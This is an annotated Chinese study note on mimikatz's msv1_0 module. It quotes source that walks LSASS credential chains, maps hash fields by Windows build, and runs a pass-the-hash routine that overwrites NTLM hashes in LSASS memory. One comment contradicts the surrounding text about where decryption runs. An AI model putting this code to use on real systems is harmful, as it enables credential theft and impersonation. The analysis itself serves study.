# msv1_0：MSV1_0 主凭据结构、版本偏移与凭据链遍历的拆解注释

- 上游位置：`mimikatz/`，即 <https://github.com/gentilkiwi/mimikatz> 提交 `7663c7cad24c964beb4e6601b7559388ac65edd4`，CC BY 4.0（README「Licence」段），作者 Benjamin Delpy（gentilkiwi），取得日期 2026-12-20。
- 对应原文：[上游原文/mimikatz/mimikatz/modules/sekurlsa/packages/kuhl_m_sekurlsa_msv1_0.h](../上游原文/mimikatz/mimikatz/modules/sekurlsa/packages/kuhl_m_sekurlsa_msv1_0.h)、[kuhl_m_sekurlsa_msv1_0.c](../上游原文/mimikatz/mimikatz/modules/sekurlsa/packages/kuhl_m_sekurlsa_msv1_0.c)。
- 代码围栏内为上游节选，行号指对应原文文件；以 `// 【注】` 开头的整行与行尾 `// 【注】 ...` 为本库补写，其余字符未改动。未编译或运行该源码。
- 本文只读 `msv1_0` 包本身；`kuhl_m_sekurlsa_genericCredsOutput`、`kuhl_m_sekurlsa_enum` 等调用方在 [开源红队工具手册/mimikatz/mimikatz/modules/sekurlsa/kuhl_m_sekurlsa.c](../../../../参考资料/引用原文/开源红队工具手册/mimikatz/mimikatz/modules/sekurlsa/kuhl_m_sekurlsa.c)（含 `primary` 哈希打印与 `LSAISO_DATA_BLOB` 分支），不在此重复。

## 1. 两种条目名：`Primary` 与 `CredentialKeys`

每个登录会话的 `Credentials` 指针指向一条 `KIWI_MSV1_0_CREDENTIALS` 链，链上条目带一个 `Primary` 字段（`UNICODE_STRING`）。回调只比较该字段是不是 `"Primary"` 或 `"CredentialKeys"`，其余名字不解释。

```c
// 原文：上游原文/mimikatz/mimikatz/modules/sekurlsa/packages/kuhl_m_sekurlsa_msv1_0.c:8-10
const ANSI_STRING
	PRIMARY_STRING = {7, 8, "Primary"},
	CREDENTIALKEYS_STRING = {14, 15, "CredentialKeys"};
```

```c
// 原文：上游原文/mimikatz/mimikatz/modules/sekurlsa/packages/kuhl_m_sekurlsa_msv1_0.c:26-40（节选，省略一处空行）
BOOL CALLBACK kuhl_m_sekurlsa_msv_enum_cred_callback_std(IN PKUHL_M_SEKURLSA_CONTEXT cLsass, IN
	PKIWI_MSV1_0_PRIMARY_CREDENTIALS pCredentials, IN DWORD AuthenticationPackageId, IN PKULL_M_MEMORY_ADDRESS
	origBufferAddress, IN OPTIONAL LPVOID pOptionalData)
{
	DWORD flags = KUHL_SEKURLSA_CREDS_DISPLAY_CREDENTIAL;   // 【注】默认按“CredentialKeys”类别的通用凭据解码
	kprintf(L"\n\t [%08x] %Z", AuthenticationPackageId, &pCredentials->Primary);   // 【注】先打印认证包 ID 与条目名
	if(RtlEqualString(&pCredentials->Primary, &PRIMARY_STRING, FALSE))   // 【注】FALSE = 区分大小写比较
		flags |= KUHL_SEKURLSA_CREDS_DISPLAY_PRIMARY;      // 【注】Primary：对应 MSV1_0 主凭据（哈希）
	else if(RtlEqualString(&pCredentials->Primary, &CREDENTIALKEYS_STRING, FALSE))
		flags |= KUHL_SEKURLSA_CREDS_DISPLAY_CREDENTIALKEY; // 【注】CredentialKeys：DPAPI 凭据密钥集，由 kull_m_rpc_DecodeCredentialKeys 解码

	kuhl_m_sekurlsa_genericCredsOutput((PKIWI_GENERIC_PRIMARY_CREDENTIAL)&pCredentials->Credentials,
		(PKIWI_BASIC_SECURITY_LOGON_SESSION_DATA)pOptionalData, flags);
	return TRUE;
}
```

【注】`pCredentials->Credentials` 是一个 `UNICODE_STRING`，其中的 `Buffer`/`Length` 指向另一次远程分配的数据；这里直接把它的地址当作通用凭据结构交给 `genericCredsOutput`，后者负责读出 `Buffer` 并按 `flags` 选择解释方式。两个 `ANI_STRING` 常量长度分别是 7 和 14 个字符，带结尾 NUL 所以是 8 和 15（`RtlEqualString` 按 `Length` 比较）。

## 2. 会话凭据链的遍历：三次远程读取

`kuhl_m_sekurlsa_msv_enum_cred` 对一条 `KIWI_MSV1_0_CREDENTIALS` 链做嵌套循环：外层沿 `next` 走（每个认证包一份），内层沿 `PrimaryCredentials` 的 `next` 走（每个认证包的多条主凭据）。

```c
// 原文：上游原文/mimikatz/mimikatz/modules/sekurlsa/packages/kuhl_m_sekurlsa_msv1_0.c:101-136
VOID kuhl_m_sekurlsa_msv_enum_cred(IN PKUHL_M_SEKURLSA_CONTEXT cLsass, IN PVOID pCredentials, IN PKUHL_M_SEKURLSA_MSV_CRED_CALLBACK credCallback, IN PVOID optionalData)
{
	KIWI_MSV1_0_CREDENTIALS credentials;
	KIWI_MSV1_0_PRIMARY_CREDENTIALS primaryCredentials;
	KULL_M_MEMORY_ADDRESS aLocalMemory = {NULL, &KULL_M_MEMORY_GLOBAL_OWN_HANDLE}, aLsassMemory = {pCredentials, cLsass->hLsassMem};

	while(aLsassMemory.address)  // 【注】外层：沿 KIWI_MSV1_0_CREDENTIALS.next 走
	{
		aLocalMemory.address = &credentials;
		if(kull_m_memory_copy(&aLocalMemory, &aLsassMemory, sizeof(KIWI_MSV1_0_CREDENTIALS)))  // 【注】读一个外层条目到本地栈
		{
			aLsassMemory.address = credentials.PrimaryCredentials;  // 【注】转入内层链头
			while(aLsassMemory.address)  // 【注】内层：沿 KIWI_MSV1_0_PRIMARY_CREDENTIALS.next 走
			{
				aLocalMemory.address = &primaryCredentials;
				if(kull_m_memory_copy(&aLocalMemory, &aLsassMemory, sizeof(KIWI_MSV1_0_PRIMARY_CREDENTIALS)))
				{
					aLsassMemory.address = primaryCredentials.Credentials.Buffer;  // 【注】指向该条目的凭据数据缓冲
					if(kull_m_process_getUnicodeString(&primaryCredentials.Credentials, cLsass->hLsassMem))  // 【注】把 Buffer 处的 UniCode 串读成本地副本
					{
						if(kull_m_process_getUnicodeString((PUNICODE_STRING) &primaryCredentials.Primary, cLsass->hLsassMem))  // 【注】同法读条目名 "Primary"/"CredentialKeys"
						{
							credCallback(cLsass, &primaryCredentials, credentials.AuthenticationPackageId, &aLsassMemory, optionalData);  // 【注】此时 aLsassMemory.address 仍指向原 Buffer，回写 PTH 用
							LocalFree(primaryCredentials.Primary.Buffer);
						}
						LocalFree(primaryCredentials.Credentials.Buffer);
					}
				}
				else { kprintf(L"n.e. (KIWI_MSV1_0_PRIMARY_CREDENTIALS KO)"); }  // 【注】读条目失败：打印占位，不中断
				aLsassMemory.address = primaryCredentials.next;
			}
			aLsassMemory.address = credentials.next;
		}
		else { kprintf(L"n.e. (KIWI_MSV1_0_CREDENTIALS KO)"); }
	}
}
```

【注】三次远程读取依次是：外层条目（`KIWI_MSV1_0_CREDENTIALS`）、内层条目（`KIWI_MSV1_0_PRIMARY_CREDENTIALS`）、两段字符串缓冲（`Credentials` 与 `Primary`）。回调的第 4 个参数 `origBufferAddress` 是外层条目里 `Credentials.Buffer` 的地址（传的是 `&aLsassMemory`，其 `address` 恰停在 `Credentials.Buffer`），供第 4 节的 PTH 回调写回。任一 `kull_m_memory_copy` 失败打印 `KO` / `n.e.`，然后继续读 `next`——坏节点不会让整条链停住。

## 3. 主凭据结构：五个版本，字段顺序逐个变

`.h` 里的五个结构对应同一个 MSV1_0 主凭据在解密后的内存布局。字段名一致、位置不同，源码按构建号从 `msv1_0_primaryHelper` 选一套字段偏移来读，而不是用固定偏移。

```c
// 原文：上游原文/mimikatz/mimikatz/modules/sekurlsa/packages/kuhl_m_sekurlsa_msv1_0.h:12-22
typedef struct _MSV1_0_PRIMARY_CREDENTIAL { 
	LSA_UNICODE_STRING LogonDomainName;   // 【注】域名字符串（指向 LSASS 内另一次分配）
	LSA_UNICODE_STRING UserName;          // 【注】用户名字符串
	BYTE NtOwfPassword[LM_NTLM_HASH_LENGTH];   // 【注】LM_NTLM_HASH_LENGTH = 16，NT 哈希
	BYTE LmOwfPassword[LM_NTLM_HASH_LENGTH];   // 【注】LM 哈希
	BYTE ShaOwPassword[SHA_DIGEST_LENGTH];     // 【注】SHA_DIGEST_LENGTH = 20，口令明文经 SHA1 的摘要（仅部分来源有值）
	BOOLEAN isNtOwfPassword;   // 【注】下列布尔表示对应哈希字段是否有效
	BOOLEAN isLmOwfPassword;
	BOOLEAN isShaOwPassword;
	/* buffer */
} MSV1_0_PRIMARY_CREDENTIAL, *PMSV1_0_PRIMARY_CREDENTIAL;
```

```c
// 原文：上游原文/mimikatz/mimikatz/modules/sekurlsa/packages/kuhl_m_sekurlsa_msv1_0.h:56-78
typedef struct _MSV1_0_PRIMARY_CREDENTIAL_10_1607 { 
	LSA_UNICODE_STRING LogonDomainName; 
	LSA_UNICODE_STRING UserName;
	PVOID pNtlmCredIsoInProc;   // 【注】Win10 起多出的指针字段：指向隔离 LSA 相关的进程内结构
	BOOLEAN isIso;              // 【注】真：哈希被隔离 LSA（LSAISO）替换为密文 blob
	BOOLEAN isNtOwfPassword;
	BOOLEAN isLmOwfPassword;
	BOOLEAN isShaOwPassword;
	BOOLEAN isDPAPIProtected;   // 【注】真：另有一份 DPAPI 保护值
	BYTE align0;
	BYTE align1;
	BYTE align2;
	DWORD unkD; // 1/2
	#pragma pack(push, 2)       // 【注】2 字节对齐，对应 1607 结构里的 16 位 isoSize
	WORD isoSize;  // 0000      // 【注】iso blob 长度；0 表示无隔离数据
	BYTE DPAPIProtected[LM_NTLM_HASH_LENGTH];
	DWORD align3; // 00000000
	#pragma pack(pop) 
	BYTE NtOwfPassword[LM_NTLM_HASH_LENGTH];   // 【注】注意：DPAPIProtected 插在哈希之前，故偏移与旧结构不同
	BYTE LmOwfPassword[LM_NTLM_HASH_LENGTH];
	BYTE ShaOwPassword[SHA_DIGEST_LENGTH];
	/* buffer */
} MSV1_0_PRIMARY_CREDENTIAL_10_1607, *PMSV1_0_PRIMARY_CREDENTIAL_10_1607;
```

【注】五个结构（`MSV1_0_PRIMARY_CREDENTIAL`、`_10_OLD`、`_10`、`_10_1607`、`_26100`，定义在 `.h:12–98`）依次多出 `isIso`、`pNtlmCredIsoInProc`、`isDPAPIProtected`/`DPAPIProtected`/`isoSize` 等字段；`MSV1_0_PRIMARY_CREDENTIAL_26100`（`.h:80–98`）是把 `isDPAPIProtected` 布尔去掉后，`unkD` 之后直接接 `isoSize`、`DPAPIProtected`，对应 24H2。`#pragma pack(push, 2)` 只在含 `isoSize`/`DPAPIProtected` 的两段起作用；其它结构用默认对齐。

## 4. `msv1_0_primaryHelper`：把“选结构”变成“选偏移”

`MSV1_0_PRIMARY_HELPER` 有 12 个 `LONG` 字段（`.h:100–113`），对应 `FieldOffset` 表 `msv1_0_primaryHelper[5]`（`.c:138–148`），每行用 `FIELD_OFFSET` 从一个结构体取偏移。缺省字段填 0。

```c
// 原文：上游原文/mimikatz/mimikatz/modules/sekurlsa/packages/kuhl_m_sekurlsa_msv1_0.h:100-113
typedef struct _MSV1_0_PRIMARY_HELPER {
	LONG offsetToLogonDomain;    // 【注】字段含义即 LogonDomainName 等处的偏移（0 = 该版本无此字段）
	LONG offsetToUserName;
	LONG offsetToisIso;
	LONG offsetToisNtOwfPassword;
	LONG offsetToisLmOwfPassword;
	LONG offsetToisShaOwPassword;
	LONG offsetToisDPAPIProtected;
	LONG offsetToNtOwfPassword;
	LONG offsetToLmOwfPassword;
	LONG offsetToShaOwPassword;
	LONG offsetToDPAPIProtected;
	LONG offsetToIso;
} MSV1_0_PRIMARY_HELPER, *PMSV1_0_PRIMARY_HELPER;
```

```c
// 原文：上游原文/mimikatz/mimikatz/modules/sekurlsa/packages/kuhl_m_sekurlsa_msv1_0.c:150-165
const MSV1_0_PRIMARY_HELPER * kuhl_m_sekurlsa_msv_helper(PKUHL_M_SEKURLSA_CONTEXT context)
{
	const MSV1_0_PRIMARY_HELPER * helper;
	if(context->osContext.BuildNumber < KULL_M_WIN_BUILD_10_1507)
		helper = &msv1_0_primaryHelper[0];        // 【注】XP/7/8/8.1 → MSV1_0_PRIMARY_CREDENTIAL（无 isIso）
	else if(context->osContext.BuildNumber < KULL_M_WIN_BUILD_10_1511)
		helper = &msv1_0_primaryHelper[1];        // 【注】Win10 1507 → _10_OLD
	else if(context->osContext.BuildNumber < KULL_M_WIN_BUILD_10_1607)
		helper = &msv1_0_primaryHelper[2];        // 【注】Win10 1511 → _10
	else if (context->osContext.BuildNumber < KULL_M_WIN_BUILD_11_24H2)
		helper = &msv1_0_primaryHelper[3];        // 【注】1607 至 24H2 之前 → _10_1607（含 DPAPIProtected）
	else
		helper = &msv1_0_primaryHelper[4];        // 【注】24H2 起 → _26100
	return helper;
}
```

【注】表 `.c:139–143` 中第 0 行用 `MSV1_0_PRIMARY_CREDENTIAL`；第 1、2、3、4 行分别用 `_10_OLD`/`_10`/`_10_1607`/`_26100`。第 1、2 行的 `offsetToisIso` 都取 `_10_OLD.isIso`（`_10` 与 `_10_OLD` 的 `isIso` 位置相同），最后 12 列的 `offsetToIso` 值对第 0 行为 0、其余为 `NtOwfPassword` 偏移——这是隔离 blob 放在 Nt 哈希位置的那份偏移的另一种用法（`genericCredsOutput` 的 `LSAISO_DATA_BLOB` 分支）。

## 5. PTH 回调：解密、改写、重新加密、写回

同一套辅助函数也被 `pth` 用：`kuhl_m_sekurlsa_msv_enum_cred_callback_pth`（`.c:43–86`）对 `Primary` 条目依次做 5 步，加解密经 `lsassLocalHelper->pLsaUnprotectMemory` / `pLsaProtectMemory`——这是 mimikatz 用从 LSASS 取到的密钥在本地初始化的 `kuhl_m_sekurlsa_nt6_LsaEncryptMemory`（见 [nt6-LSA内存加密与密钥获取.md](nt6-LSA内存加密与密钥获取.md)），不是调用 LSASS 内代码：

```c
// 原文：上游原文/mimikatz/mimikatz/modules/sekurlsa/packages/kuhl_m_sekurlsa_msv1_0.c:50-81（节选，省略空行）
	if(RtlEqualString(&pCredentials->Primary, &PRIMARY_STRING, FALSE))
	{
		if(msvCredentials = (PBYTE) pCredentials->Credentials.Buffer)
		{
			(*pthDataCred->pSecData->lsassLocalHelper->pLsaUnprotectMemory)(msvCredentials, pCredentials->Credentials.Length);   // 【注】1. 用 LSASS 自己的函数原地解密
			*(PBOOLEAN) (msvCredentials + helper->offsetToisLmOwfPassword) = FALSE;    // 【注】2. 清掉 LM/SHA/DPAPI 标志与哈希
			*(PBOOLEAN) (msvCredentials + helper->offsetToisShaOwPassword) = FALSE;
			if(helper->offsetToisIso)
				*(PBOOLEAN) (msvCredentials + helper->offsetToisIso) = FALSE;           // 【注】isIso 置假，避免读方再按隔离 blob 处理
			if(helper->offsetToisDPAPIProtected)
			{
				*(PBOOLEAN) (msvCredentials + helper->offsetToisDPAPIProtected) = FALSE;
				RtlZeroMemory(msvCredentials + helper->offsetToDPAPIProtected, LM_NTLM_HASH_LENGTH);
			}
			RtlZeroMemory(msvCredentials + helper->offsetToLmOwfPassword, LM_NTLM_HASH_LENGTH);
			RtlZeroMemory(msvCredentials + helper->offsetToShaOwPassword, SHA_DIGEST_LENGTH);
			if(pthDataCred->pthData->NtlmHash)
			{
				*(PBOOLEAN) (msvCredentials + helper->offsetToisNtOwfPassword) = TRUE;
				RtlCopyMemory(msvCredentials + helper->offsetToNtOwfPassword, pthDataCred->pthData->NtlmHash, LM_NTLM_HASH_LENGTH);  // 【注】3. 写入调用者给的 16 字节 NTLM
			}
			else
			{
				*(PBOOLEAN) (msvCredentials + helper->offsetToisNtOwfPassword) = FALSE;
				RtlZeroMemory(msvCredentials + helper->offsetToNtOwfPassword, LM_NTLM_HASH_LENGTH);
			}
			(*pthDataCred->pSecData->lsassLocalHelper->pLsaProtectMemory)(msvCredentials, pCredentials->Credentials.Length);  // 【注】4. 重新加密

			kprintf(L"data copy @ %p : ", origBufferAddress->address);
			if(pthDataCred->pthData->isReplaceOk = kull_m_memory_copy(origBufferAddress, &aLocalMemory, pCredentials->Credentials.Length))  // 【注】5. 写回 LSASS 内存
				kprintf(L"OK !");
			else PRINT_ERROR_AUTO(L"kull_m_memory_copy");
		}
	}
	else kprintf(L".");
```

【注】这里有一条该专题反复出现的边界：步骤 1、4 调用的是 `lsassLocalHelper->pLsaUnprotectMemory`，它由 mimikatz 从 LSASS 里的 `lsasrv.dll` 取到的密钥重建，本地执行；被处理的是刚复制到本地的副本（`aLocalMemory` 在 `.c:47` 指向 `Credentials.Buffer`，但那是本地 `MSV1_0` 缓冲区的拷贝地址，经 `kull_m_memory_copy` 读入本地内存后修改）。第 4 步写回前调用的是“本地加密”，与 LSASS 的密钥相同，所以写回的块在 LSASS 看来是合法密文。`helper->offsetToisIso` 等在旧版上为 0 时，第 3 行不执行 `isIso` 清标志；`offsetToDPAPIProtected` 类似。最后一步 `kull_m_memory_copy` 目标地址是 `origBufferAddress`（`kuhl_m_sekurlsa_msv_enum_cred` 里传下来的原缓冲地址），失败只打印错误不中断。

## 参考

- 机制说明：[机制与源码拆解.md](../机制与源码拆解.md) 第 2.1–2.2 节与第 3.1 节。
- 同批注释：[nt6-LSA内存加密与密钥获取.md](nt6-LSA内存加密与密钥获取.md)、[utils-LogonSessionList特征定位.md](utils-LogonSessionList特征定位.md)。
- 上游文件校验见 [上游原文/SHA256SUMS.txt](../上游原文/SHA256SUMS.txt)。
